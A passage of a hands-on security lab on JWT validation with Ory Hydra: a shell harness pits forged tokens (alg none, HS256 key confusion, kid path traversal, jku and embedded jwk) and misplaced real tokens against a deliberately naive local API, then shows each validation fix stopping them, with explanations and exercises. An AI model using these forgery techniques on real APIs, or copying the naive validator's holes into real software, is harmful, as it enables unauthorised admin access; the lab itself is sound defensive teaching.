echo "short-lived token: exp - iat = $(b64json "$(echo "$SHORT" | cut -d. -f2)" | j 'd["exp"]-d["iat"]') s"
REV=$(login reports-web https://api.example.com | j 'd["access_token"]')
curl -s -o /dev/null -w "POST /oauth2/revoke -> %{http_code}\n" -u reports-web:lab03-secret-reports-web -d "token=$REV" $PUB/oauth2/revoke
echo "introspection after revoke: active=$(curl -s -d "token=$REV" $ADM/admin/oauth2/introspect | j 'd["active"]')"

echo
echo "== 3. Mallory forges admin tokens from public information only (Hydra's JWKS, her own token's header)"
./bin/mallory $PUB/ "$AT" tokens.json > mallory.log 2>&1 & MPID=$!
for _ in $(seq 30); do [ -s tokens.json ] && break; sleep 0.2; done; sleep 0.3
cut -c21- mallory.log

if [ -n "${PAUSE:-}" ]; then
  { echo "AT='$AT'"; echo "IDT='$IDT'"; echo "BILL='$BILL'"; echo "SHORT='$SHORT'"; echo "REV='$REV'"
    for i in 0 1 2 3 4 5; do echo "F$i='$(j "d[$i]['Token']" < tokens.json)'   # $(j "d[$i]['Name']" < tokens.json)"; done; } > tokens.env
  echo; echo "PAUSED: Hydra and Mallory are running. In another terminal: cd $PWD && source tokens.env"
  echo "Then e.g.: ./bin/api -fix alg &  and  curl -i -H \"Authorization: Bearer \$F1\" $API/admin/users"
  echo "Press Enter here to continue with the full matrix (this deletes tokens.env at the end)."; read -r _ < /dev/tty
fi

# name|path|token
CASES=("Asha's token, GET /reports|/reports|$AT" "Asha's token, GET /admin/users|/admin/users|$AT")
for i in 0 1 2 3 4 5; do
  CASES+=("$(j "d[$i]['Name']" < tokens.json)|/admin/users|$(j "d[$i]['Token']" < tokens.json)")
done
CASES+=("expired 1 s token (+leeway)|/reports|$SHORT" "token for billing API|/reports|$BILL" "Asha's ID token|/reports|$IDT" "revoked at Hydra|/reports|$REV")
STAGES=("naive|" "+alg|alg" "+keys|alg,keys" "+claims|alg,keys,claims" "+aud|alg,keys,claims,aud" "+introspect|alg,keys,claims,aud,introspect" "+aud +typ|alg,keys,claims,aud,typ")

WAIT=$(( T_SHORT + 33 - $(date +%s) )); [ $WAIT -gt 0 ] && { echo; echo "(waiting ${WAIT}s so the 1 s token is past exp plus the API's 30 s leeway)"; sleep $WAIT; }

declare -A RES
echo
echo "== 4. Every token against every stage of the API (status codes; 200 on /admin/users means Mallory is admin)"
for s in "${!STAGES[@]}"; do
  IFS='|' read -r sname sfix <<< "${STAGES[$s]}"
  rm -f api.log; ./bin/api -fix "$sfix" >> api.log 2>&1 & APID=$!
  until curl -s -o /dev/null $API/reports; do sleep 0.1; done
  : > api.log
  for c in "${!CASES[@]}"; do
    IFS='|' read -r name path tok <<< "${CASES[$c]}"
    RES[$s,$c]=$(curl -s -o /dev/null -w '%{http_code}' -H "Authorization: Bearer $tok" "$API$path")
  done
  sleep 0.2; cp api.log "tmp.log.$s"
  kill $APID; wait $APID 2>/dev/null; APID=
done
printf '| %-36s |' "Token"; for s in "${!STAGES[@]}"; do printf ' %s |' "${STAGES[$s]%%|*}"; done; echo
printf '|%s|' "---"; for s in "${!STAGES[@]}"; do printf '%s|' "---"; done; echo
for c in "${!CASES[@]}"; do
  printf '| %-36s |' "${CASES[$c]%%|*}"; for s in "${!STAGES[@]}"; do printf ' %s |' "${RES[$s,$c]}"; done; echo
done

echo
echo "== 5. What each fix newly rejected (the API's own log)"
for s in $(seq 1 $(( ${#STAGES[@]} - 1 ))); do
  prev=$(( s - 1 )); [ $s -eq 6 ] && prev=4
  echo "-- ${STAGES[$s]%%|*} (fixes: ${STAGES[$s]#*|})"
  for c in "${!CASES[@]}"; do
    [ "${RES[$s,$c]}" != "${RES[$prev,$c]}" ] && printf '   %-36s %s\n' "${CASES[$c]%%|*}" "$(sed -n "$((c + 1))p" "tmp.log.$s" | sed -E 's/^\[api\] GET \/[a-z/]+ +-> //')"
  done
done

echo
echo "== 6. One exchange in full: alg none against the naive API, then against the fixed API"
NONE=$(j "d[1]['Token']" < tokens.json)
for sfix in "" "alg,keys,claims,aud,introspect"; do
  rm -f api.log; ./bin/api -fix "$sfix" >> api.log 2>&1 & APID=$!
  until curl -s -o /dev/null $API/reports; do sleep 0.1; done
  echo "-- fixes=[${sfix}]"
  echo "GET /admin/users  Authorization: Bearer ${NONE:0:30}…${NONE: -12}"
  curl -s -i -H "Authorization: Bearer $NONE" $API/admin/users | tr -d '\r' | grep -v '^Date:\|^Content-Length:\|^X-Content-Type-Options:'
  kill $APID; wait $APID 2>/dev/null; APID=
done

echo
echo "== 7. Mallory's server log (who fetched her JWKS)"
grep fetched mallory.log | cut -c21-
```

```bash
cd demos/06-labs/lab-03-naive-jwt
./run.sh            # or PAUSE=1 ./run.sh to stop after step 3 and explore by hand
```

Output (Ory Hydra v26.2.0 built from source with SQLite, Go 1.27.4, curl 8.14.1, captured 2026-11-29):

```text
Hydra v26.2.0, go1.27.4, curl 8.14.1

== 1. Asha logs in to the reports web app; Hydra issues a JWT access token and an ID token
access token header:  {"alg": "RS256", "kid": "…", "typ": "JWT"}
access token payload: {"aud": ["https://api.example.com"], "client_id": "reports-web", "iss": "http://127.0.0.1:23710/", "jti": "…", "scp": ["openid", "reports.read"], "sub": "asha"}
ID token header:      {"alg": "RS256", "kid": "…", "typ": "JWT"}
ID token payload:     {"at_hash": "…", "aud": ["reports-web"], "iss": "http://127.0.0.1:23710/", "jti": "…", "nonce": "nonce-13935-lab03", "sid": "…", "sub": "asha"}
JWKS at http://127.0.0.1:23710/.well-known/jwks.json: RSA/RS256/sig, RSA/RS256/sig

== 2. More real tokens: one for another API, one that expires after 1 s, one revoked at Hydra
billing token aud: ['https://billing.example.com']
short-lived token: exp - iat = 2 s
POST /oauth2/revoke -> 200
introspection after revoke: active=False

== 3. Mallory forges admin tokens from public information only (Hydra's JWKS, her own token's header)
tampered payload, real signature     header={"alg":"RS256","kid":"e2024a3c-9b22-4c5e-a649-c23831507db4","typ":"JWT"}
alg none                             header={"alg":"none","typ":"JWT"}
HS256 keyed with Hydra public key    header={"alg":"HS256","kid":"e2024a3c-9b22-4c5e-a649-c23831507db4","typ":"JWT"}
kid ../../dev/null, HS256 empty key  header={"alg":"HS256","kid":"../../../../../../../../../../../../../../../../dev/null","typ":"JWT"}
jku to Mallory's JWKS                header={"alg":"RS256","jku":"http://127.0.0.1:23702/jwks.json","kid":"e2024a3c-9b22-4c5e-a649-c23831507db4","typ":"JW...
embedded jwk header                  header={"alg":"RS256","jwk":{"alg":"RS256","e":"AQAB","kid":"e2024a3c-9b22-4c5e-a649-c23831507db4","kty":"RSA","n":"r...

(waiting 32s so the 1 s token is past exp plus the API's 30 s leeway)

== 4. Every token against every stage of the API (status codes; 200 on /admin/users means Mallory is admin)
| Token                                | naive | +alg | +keys | +claims | +aud | +introspect | +aud +typ |
|---|---|---|---|---|---|---|---|
| Asha's token, GET /reports           | 200 | 200 | 200 | 200 | 200 | 200 | 401 |
| Asha's token, GET /admin/users       | 403 | 403 | 403 | 403 | 403 | 403 | 401 |
| tampered payload, real signature     | 401 | 401 | 401 | 401 | 401 | 401 | 401 |
| alg none                             | 200 | 401 | 401 | 401 | 401 | 401 | 401 |
| HS256 keyed with Hydra public key    | 200 | 401 | 401 | 401 | 401 | 401 | 401 |
| kid ../../dev/null, HS256 empty key  | 200 | 401 | 401 | 401 | 401 | 401 | 401 |
| jku to Mallory's JWKS                | 200 | 200 | 401 | 401 | 401 | 401 | 401 |
| embedded jwk header                  | 200 | 200 | 401 | 401 | 401 | 401 | 401 |
| expired 1 s token (+leeway)          | 200 | 200 | 200 | 401 | 401 | 401 | 401 |
| token for billing API                | 200 | 200 | 200 | 200 | 401 | 401 | 401 |
| Asha's ID token                      | 200 | 200 | 200 | 200 | 401 | 401 | 401 |
| revoked at Hydra                     | 200 | 200 | 200 | 200 | 200 | 401 | 401 |

== 5. What each fix newly rejected (the API's own log)
-- +alg (fixes: alg)
   alg none                             401 alg "none" not allowed
   HS256 keyed with Hydra public key    401 alg "HS256" not allowed
   kid ../../dev/null, HS256 empty key  401 alg "HS256" not allowed
-- +keys (fixes: alg,keys)
   jku to Mallory's JWKS                401 bad RSA signature
   embedded jwk header                  401 bad RSA signature
-- +claims (fixes: alg,keys,claims)
   expired 1 s token (+leeway)          401 expired 33s ago
-- +aud (fixes: alg,keys,claims,aud)
   token for billing API                401 aud [https://billing.example.com] does not contain https://api.example.com
   Asha's ID token                      401 aud [reports-web] does not contain https://api.example.com
-- +introspect (fixes: alg,keys,claims,aud,introspect)
   revoked at Hydra                     401 introspection: active=false
-- +aud +typ (fixes: alg,keys,claims,aud,typ)
   Asha's token, GET /reports           401 typ "JWT" is not at+jwt
   Asha's token, GET /admin/users       401 typ "JWT" is not at+jwt
   revoked at Hydra                     401 typ "JWT" is not at+jwt

== 6. One exchange in full: alg none against the naive API, then against the fixed API
-- fixes=[]
GET /admin/users  Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSl…YWxsb3J5In0.
HTTP/1.1 200 OK
Content-Type: application/json

{"for":"mallory","users":["asha","ravi"]}
-- fixes=[alg,keys,claims,aud,introspect]
GET /admin/users  Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSl…YWxsb3J5In0.
HTTP/1.1 401 Unauthorized
Content-Type: text/plain; charset=utf-8
Www-Authenticate: Bearer realm="reports", error="invalid_token", error_description="alg 'none' not allowed"

invalid_token

== 7. Mallory's server log (who fetched her JWKS)
JWKS fetched from 127.0.0.1 by Go-http-client/1.1
JWKS fetched from 127.0.0.1 by Go-http-client/1.1
```

The block above is `output.2.txt`; the other captured run (`output.txt`) produced the same matrix, the same log reasons and the same HTTP exchanges. Only random and timing values differed: key IDs, `jti`, `sid` and `at_hash` (shown as `…`), the `nonce`, the modulus at the end of the embedded `jwk` line, and the wait (33 s instead of 32 s), so its log says `expired 34s ago`. `exp - iat` of the short token was 2 s in both captured runs and 1 s in a later rerun, because both claims are whole seconds.

## Reading the output

### Steps 1 and 2: what Hydra issued

- **Both tokens say `typ: JWT` and `alg: RS256`,** and they carry different `kid`s. The JWKS publishes two RSA keys with nothing in them to say which signs access tokens and which signs ID tokens (Hydra keeps them in the key sets `hydra.jwt.access-token` and `hydra.openid.id-token`, [[07 - Hydra JWKS and Key Rotation]]). A validator that accepts "any key in the JWKS" accepts both kinds of token.
- **The access token's `aud` is the API** (granted at consent through `grant_access_token_audience`), and its scopes are in `scp`, a list. **The ID token's `aud` is the client ID**, `reports-web`, and it carries `nonce`, `at_hash` and `sid`. That difference in `aud` is the one thing that keeps the two apart in step 4.
- **Revocation worked at Hydra:** `POST /oauth2/revoke` returned `200` and introspection now says `active=False`. Whether the API notices is a different question.

### Step 3: Mallory's headers

Every header names an algorithm, and three of them name a key Mallory chose (`kid` traversal, `jku`, `jwk`). Each line is the token telling the validator how to check the token. Section 7 at the end shows the `jku` header doing a second kind of damage: Mallory's server received two requests from `Go-http-client/1.1`, the API, one in the naive stage and one in the `+alg` stage. An API that follows URLs from tokens will fetch any URL Mallory writes there, including internal ones: server-side request forgery (SSRF).

### Step 4, column by column

- **naive.** Mallory reads `/admin/users` with five of her six forgeries (`200` on the admin endpoint), and every Hydra token in the wrong place is accepted. Only the tampered payload fails, because its header is honest: `RS256` with Hydra's real `kid`, so the naive branch verifies the RSA signature with Hydra's key, and it does not match. Asha's own token gets `403` on the admin endpoint, as it should: the scope check works, and it is useless against forgeries.
- **+alg.** The allow-list kills the three attacks that change the algorithm: `none`, key confusion and the `kid` traversal (which only worked because the empty file became an HMAC key). The log reasons in section 5 show the API refused them before touching any key. `jku` and `jwk` still pass: their header says `RS256`, which is allowed, and the key is still Mallory's.
- **+keys.** With keys only from Hydra's JWKS, selected by `kid`, the `jku` and `jwk` tokens are verified against Hydra's real key for that `kid`, and the signature fails (`bad RSA signature`). All six forgeries are now dead. Mallory's server log shows no fetch in this stage or later.
- **+claims.** The 1-second token from `reports-short` was accepted in every earlier stage, 30 seconds after it expired. Requiring `exp`, with 30 seconds of leeway, kills it (`expired 33s ago`). The leeway is why the script waits: a token that expired 10 seconds ago would still pass. RFC 7519 allows "some small leeway, usually no more than a few minutes" ([RFC 7519 §4.1.4](https://www.rfc-editor.org/rfc/rfc7519#section-4.1.4)), and every second of it extends every token's life.
- **+aud.** Two real, correctly signed, unexpired Hydra tokens were still accepted: one minted for `https://billing.example.com`, and Asha's ID token, whose audience is the client `reports-web`. The audience check rejects both. This is cross-JWT confusion against a real issuer; without `aud`, a token any of Hydra's clients receives works at every API that trusts Hydra.
- **+introspect.** The revoked token was still accepted by every local check, because nothing in the token changed when Hydra revoked it. Asking Hydra (`POST /admin/oauth2/introspect`) returns `active: false`, and the API refuses it. The price is one call to Hydra per request (or a short cache), which is the trade-off [[10 - Tokens vs Sessions]] describes.
- **+aud +typ.** Requiring `typ: at+jwt`, as RFC 9068 §4 asks of resource servers, rejects *Asha's legitimate token*: Hydra v26.2.0 issues JWT access tokens with `typ: JWT`. The column is all `401`. With Hydra, `aud` is what separates access tokens from ID tokens; `typ` cannot.

### Section 6: what the client sees

The naive API answered Mallory's `alg: none` token with `200 OK` and the user list. The fixed API answered `401 Unauthorized` with `WWW-Authenticate: Bearer realm="reports", error="invalid_token", error_description="alg 'none' not allowed"`, the RFC 6750 shape. A client that receives `invalid_token` may get a new token and retry; one that receives `403 insufficient_scope` should not retry with the same token, because asking again will not add the scope.

> [!danger] Production-critical
> A validator that verifies the signature but lets the header choose the algorithm or the key gives anyone admin access, with nothing more than the issuer's public JWKS. A validator that verifies the signature correctly but skips `aud` accepts every token the issuer ever gave to any client. Run a negative test suite like this one against every validator and gateway you deploy.

## Explore by hand

Run `PAUSE=1 ./run.sh`. After step 3 it writes `tokens.env` (the real tokens as `AT`, `IDT`, `BILL`, `SHORT`, `REV`, and the forgeries as `F0` to `F5`) and waits with Hydra and Mallory running. In a second terminal:

```bash
cd demos/06-labs/lab-03-naive-jwt
source tokens.env
./bin/api -fix alg &
curl -i -H "Authorization: Bearer $F1" http://127.0.0.1:23701/admin/users   # alg none
curl -i -H "Authorization: Bearer $F4" http://127.0.0.1:23701/admin/users   # jku
kill %1
```

Captured while paused (same versions and date):

```text
HTTP/1.1 401 Unauthorized
Content-Type: text/plain; charset=utf-8
Www-Authenticate: Bearer realm="reports", error="invalid_token", error_description="alg 'none' not allowed"
X-Content-Type-Options: nosniff
Date: Sun, 29 Nov 2026 17:40:33 GMT
Content-Length: 14

invalid_token

HTTP/1.1 200 OK
Content-Type: application/json
Date: Sun, 29 Nov 2026 17:40:33 GMT
Content-Length: 42

{"for":"mallory","users":["asha","ravi"]}
```

With only the algorithm fix, `alg: none` is refused and the `jku` forgery still makes Mallory admin. Try other combinations, in particular `-fix keys` *without* `alg`: the HS256 `kid` traversal token then fails (the key comes from the JWKS), but think about what a `kid` that matches a real key and `alg: HS256` would do in that configuration, and check your answer against the code (the HMAC secret is empty when the key comes from the JWKS). Press Enter in the first terminal to let `run.sh` finish; it deletes `tokens.env` on exit.

## Expected browser behaviour

This lab has no login page; the browser matters only as a place to inspect things.

- **The API without a token.** Opening `http://127.0.0.1:23701/reports` in Chrome shows the plain-text body `missing bearer token` (captured with headless Chrome 148.0.7778.178 while paused: `<pre …>missing bearer token</pre>`). In DevTools (F12), the Network panel shows `401` with `WWW-Authenticate: Bearer realm="reports"` and no error code, as RFC 6750 asks for a request without credentials. A browser never attaches a bearer token by itself; that is the client's job, which is why bearer APIs are not exposed to cross-site request forgery the way cookie sessions are ([[06 - CSRF]]).
- **Hydra's key set.** `http://127.0.0.1:23710/.well-known/jwks.json` shows two RSA keys with `use: sig`, `alg: RS256`, a `kid`, and the modulus `n` and exponent `e`. That page is everything Mallory needed.
- **Decoding a token in the Console.** Paste a token from `tokens.env` and decode its header with `JSON.parse(atob(t.split('.')[0].replace(/-/g,'+').replace(/_/g,'/')))`. Decoding is not validating: the Console will happily show you Mallory's `admin` claim.

[[01 - Browser DevTools for Identity]] covers these panels in depth.

## How to verify success

- [ ] Your `./run.sh` matrix matches the captured one exactly (the status codes do not depend on random values).
- [ ] You predicted, before running, which stage stops each token, and you can explain every prediction you got wrong.
- [ ] In the naive column, five forgeries return `200` on `/admin/users`; in the `+introspect` column, only row 1 returns `200` and row 2 returns `403`.
- [ ] Mallory's log shows JWKS fetches only for the naive and `+alg` stages.
- [ ] You can explain why the `+aud +typ` column rejects Asha's legitimate token, and why that is a Hydra-specific result.

## Common errors and fixes

| Symptom | Cause | Fix |
|---|---|---|
| `Hydra not found at ../../bin/hydra` | The Ory binaries were not built | Run `demos/build-ory.sh`, or `export ORY_BIN=/path/to/dir/with/hydra` |
| `bind: address already in use` on 23701 | An `api` from `PAUSE=1` exploration is still running | `pkill -f bin/api` |
| Every request returns `401 iss ... is not ...` at `+claims` | The issuer string differs by the trailing slash | Use exactly `urls.self.issuer`, `http://127.0.0.1:23710/`, as the `-issuer` flag |
| The expired token is still `200` at `+claims` | You sent it within 30 seconds of expiry | That is the leeway; wait, or run the API with a smaller leeway (exercise 3) |
| `unknown kid` for a real Hydra token | Hydra was restarted after the API started, so it has new keys (in-memory database) | Restart the API; real APIs refresh the JWKS when they see an unknown `kid`, with a rate limit ([[03 - Discovery, JWKS and Key Rotation]]) |
| `+introspect` rejects everything | Wrong `-hydra-admin` URL, or introspection sent to the public port | Introspection is `POST /admin/oauth2/introspect` on the admin port (23711) |
| `go build` fails with a module error | Run from outside the lab folder | `cd demos/06-labs/lab-03-naive-jwt` first; the module needs no downloads |

## Cleanup

`run.sh` stops Hydra, Mallory and the API and deletes the cached keys, the forged tokens and `tokens.env` on exit. To remove everything it generated:

```bash
pkill -f 'bin/(api|mallory)'; rm -rf bin keys tokens.json tokens.env hydra.log api.log mallory.log
```

## Extension exercises

1. **Replace the hand-written checks with a library.** Rewrite `validate` with `github.com/golang-jwt/jwt/v5` (`WithValidMethods`, `WithIssuer`, `WithAudience`, `WithExpirationRequired`, `WithLeeway`) and a key function that looks up `kid` in Hydra's JWKS. Run the matrix and confirm the result equals the `+aud` column. Then remove `WithExpirationRequired` and craft the case where that matters (you need a signing key the API trusts; generate one and add it to the API's trusted set for the test).
2. **Refresh keys safely.** Make the API refetch Hydra's JWKS when it sees an unknown `kid`, at most once every 60 seconds. Restart Hydra mid-run and confirm new tokens work without restarting the API, while Mallory cannot trigger a fetch storm with random `kid`s.
3. **Leeway.** Add a `-leeway` flag, set it to 0, and send the short token 3 seconds after issue. Then skew your test by issuing a token with `nbf` in the future (from your own signing key) and find the smallest leeway that tolerates a 20-second clock difference.
4. **Introspection cache.** Cache positive introspection results for 30 seconds keyed by `jti`. Measure how long a revocation takes to reach the API, and what happens to the load on Hydra's admin port.
5. **Protect the admin API.** Hydra's admin port, including introspection, has no authentication of its own in v26.2.0 ([[06 - Hydra Tokens - Opaque, JWT, Introspection and Revocation]]). Put a reverse proxy with a shared secret in front of it and make the API send the secret.
6. **Oathkeeper.** Configure Oathkeeper's `jwt` authenticator in front of this API in [[Lab 11 - Protecting an API with Oathkeeper]], first with only `jwks_urls`, and run the twelve tokens. Then add `trusted_issuers` and `target_audience` and compare with the `+aud` column.

## Key takeaways

- "We verify the signature" is not a validation strategy. The naive API verified signatures and still made Mallory admin five ways, using only Hydra's public key set.
- The receiver decides the algorithm, the key source, the issuer and the audience from its own configuration. The token's header may only select a key the receiver already trusts, by `kid`.
- The algorithm allow-list stops `none`, key confusion and HMAC tricks; keys-only-from-the-issuer stops `jku` and `jwk` (and the SSRF that comes with `jku`).
- Correctly signed tokens are dangerous in the wrong place: an expired token, a token for another API and an ID token all passed until `exp` and `aud` were required.
- With Hydra v26.2.0, access and ID tokens both carry `typ: JWT` and verify against the same JWKS. `aud` is the claim that keeps ID tokens out of APIs; a strict `typ: at+jwt` check rejects every Hydra access token.
- Local validation cannot see revocation. Only introspection (or short lifetimes, or a deny-list) made the revoked token fail.
- Answer bad tokens with `401 invalid_token` and missing privileges with `403 insufficient_scope`, and keep the error description vague in production.

## Common misconceptions

- **"Our API checks the signature, so forged tokens are impossible."** It checks *a* signature, with an algorithm and a key the token chose, until you pin both.
- **"The JWKS is public, so it cannot help an attacker."** It is exactly what key confusion and the `kid` tricks are built from.
- **"An expired token is harmless."** Only to a validator that requires `exp`. The naive API accepted a token 33 seconds after it expired, and would have accepted it forever.
- **"If Hydra signed it, it is for us."** Hydra signs tokens for every client and every API. `aud` says which one.
- **"RFC 9068 says require `at+jwt`, so do it everywhere."** Do it for issuers that send it. Hydra v26.2.0 does not, and the check locks out every legitimate user.
- **"Revoking the token at Hydra logs Mallory out of the API."** Not for an API that validates locally (row 12 until `+introspect`).

## Self-check questions

1. Why did the tampered-payload token fail even against the naive API, while the `alg: none` token succeeded?
2. Which three tokens did the algorithm allow-list stop, and why did the `kid` traversal token fall to an algorithm check rather than a key check?
3. After `+alg`, why did the `jku` and `jwk` tokens still pass, and what exactly made them fail at `+keys`?
4. Which real Hydra tokens passed every check up to `+claims`, and what single check stopped them?
5. Why does a strict `typ: at+jwt` check reject Asha's legitimate token, and what should a Hydra resource server rely on instead?
6. Why did the revoked token pass every local check, and what are two ways to make revocation reach the API?

> [!success]- Answers
> 1. The tampered token's header was honest (`RS256` with Hydra's real `kid`), so even the naive branch verified the RSA signature with Hydra's key, and the signature did not match the new payload. The `alg: none` token told the naive branch to skip verification, and it did.
> 2. `alg: none`, HS256 keyed with Hydra's public key, and the `kid` traversal token. The traversal only worked because the naive branch used the empty file as an HMAC key for `HS256`; once `HS256` is not allowed, the token is refused before any file is read.
> 3. Their header said `RS256`, which the allow-list permits, and the naive key lookup still took the key from `jku` or `jwk`, which was Mallory's. At `+keys` the API used only Hydra's key for that `kid` from the JWKS it fetched itself, and Mallory's signature does not verify with Hydra's key.
> 4. The token for `https://billing.example.com` and Asha's ID token (audience `reports-web`). The `aud` check, requiring `https://api.example.com`, stopped both. (The expired token was stopped one stage earlier by the required `exp`.)
> 5. Hydra v26.2.0 sends `typ: JWT` on JWT access tokens, not `at+jwt`. A Hydra resource server should accept `typ: JWT` and require its own identifier in `aud`, which ID tokens (audience: the client ID) never contain.
> 6. A JWT's validity depends only on its signature and claims, and neither changes when Hydra records a revocation. Introspection at Hydra on every request (or with a short cache), short access-token lifetimes with revocable refresh tokens, or a `jti` deny-list consulted by the API make revocation effective.

## Exercises

1. Draw the matrix from memory with a blank column for a stage that has only `aud` and `claims` (no `alg`, no `keys`). Then run the API with `-fix claims,aud` in paused mode and check your column.
2. Add an `x5u` attack to `mallory`: serve a self-signed certificate for her key and put its URL in `x5u`. Extend the naive branch to follow it, and confirm the `+keys` stage refuses it without fetching anything.
3. Change the API so the admin endpoint also requires `client_id` to be in an allow-list of trusted clients. Which tokens in the matrix does this stop on its own, and which does it not?
4. Write a one-page negative test plan for a gateway in front of three APIs that all trust the same Hydra: list the tokens you would mint or forge, the endpoint each goes to, and the expected status code.

## What changed in your mental model?

Before: a JWT is safe if its signature verifies, and the attacks are old library bugs. After: verification is a decision the receiver makes from its own configuration, and every place where the token gets a say (the algorithm, the key, the key's location) is a way in. Even with the cryptography pinned down, a correctly signed token is only valid *for this API, now, and still*, which is what `aud`, `exp` and introspection check. You watched each fix remove a specific set of attacks and leave the rest standing.

## Can you explain this to a teammate?

A teammate says: "Our API fetches Hydra's JWKS and checks the signature with the key matching the `kid`, so we're covered." Using the `+keys` column of the matrix, explain in two minutes which three of the twelve tokens their API still accepts, why each one is dangerous, and the two checks to add.

## Red-team this design

> A team protects five internal APIs with one shared middleware. It decodes the JWT header, loads the key from `jku` if present (so partners can use their own issuers) or otherwise from Hydra's JWKS by `kid`, and verifies with "the algorithm in the header, if the library supports it". It checks `exp` when present and forwards `sub` and `scp` to the API. All five APIs share the middleware configuration, so no audience is set. Hydra issues JWT access tokens and ID tokens to twelve clients. Revocation is "handled by Hydra". The middleware logs the full token on every rejection.

What can go wrong?

> [!success]- Discussion
> - **`jku` for partners:** Mallory hosts her own key set and signs anything, and the middleware fetches any URL she names (SSRF into the internal network). Partner issuers belong in configuration as a fixed list of issuer and JWKS URL pairs, never in the token.
> - **Algorithm from the header:** `none` and RS256-to-HS256 key confusion are open, depending on the library. Pin `RS256` (or whatever each configured issuer uses).
> - **`exp` only when present:** any trusted signer's token without `exp` lives forever. Require it.
> - **No audience across five APIs:** a token for any one API works at all five, and any of the twelve clients' ID tokens works everywhere (row 11 of the matrix). Give each API its own identifier, request it as the audience, and require it per API.
> - **"Revocation handled by Hydra":** local validation never sees it (row 12). Use short lifetimes, or introspect for sensitive endpoints.
> - **Logging full tokens on rejection:** a rejected-but-valid token (wrong audience, expired by seconds) becomes a credential in the log store. Log the `jti`, `iss`, `aud` and the reason, never the token.
> - **Better design:** per-issuer configuration with a fixed JWKS URL and algorithm list, required `iss`, `aud` (per API), `exp` and `sub`, introspection or short lifetimes, and this lab's twelve tokens as a test suite in CI.

## Common interview and system-design question

*"Your API receives JWT access tokens from an OpenID Connect provider. Walk me through validating them, and tell me what goes wrong if you skip each step."* A strong answer gives the order (structure; `typ` where the issuer sets it; `alg` against an allow-list; key from the issuer's JWKS by `kid`, never from `jku`, `x5u` or `jwk`; signature; `iss`; `aud`; `exp` required with small leeway; `nbf`; `sub`; scopes) and pairs each with its attack (`alg: none`, key confusion, `kid` injection, `jku` SSRF and key substitution, tokens from another issuer, cross-API and ID-token confusion, replay of expired tokens). Strong candidates mention RFC 8725 and RFC 9068, know their provider's quirks (Hydra v26.2.0: `typ: JWT`, scopes in `scp`, audience from `grant_access_token_audience`), handle key rotation by refetching the JWKS on an unknown `kid` with a rate limit, return RFC 6750 errors, and bring up revocation (introspection, short lifetimes) before being asked.

## What to build next

Do [[Lab 04 - OAuth Code Flow with PKCE by Hand]], which slows down the flow this lab ran in a few lines of `run.sh` and walks it in a real browser. Later, [[Lab 06 - Decoding and Validating Tokens]] builds a proper validation tool in Python for ID and access tokens, and [[Lab 11 - Protecting an API with Oathkeeper]] moves these checks into a gateway; reuse this lab's twelve tokens as the test suite for both.

**Next:** [[Lab 04 - OAuth Code Flow with PKCE by Hand]]
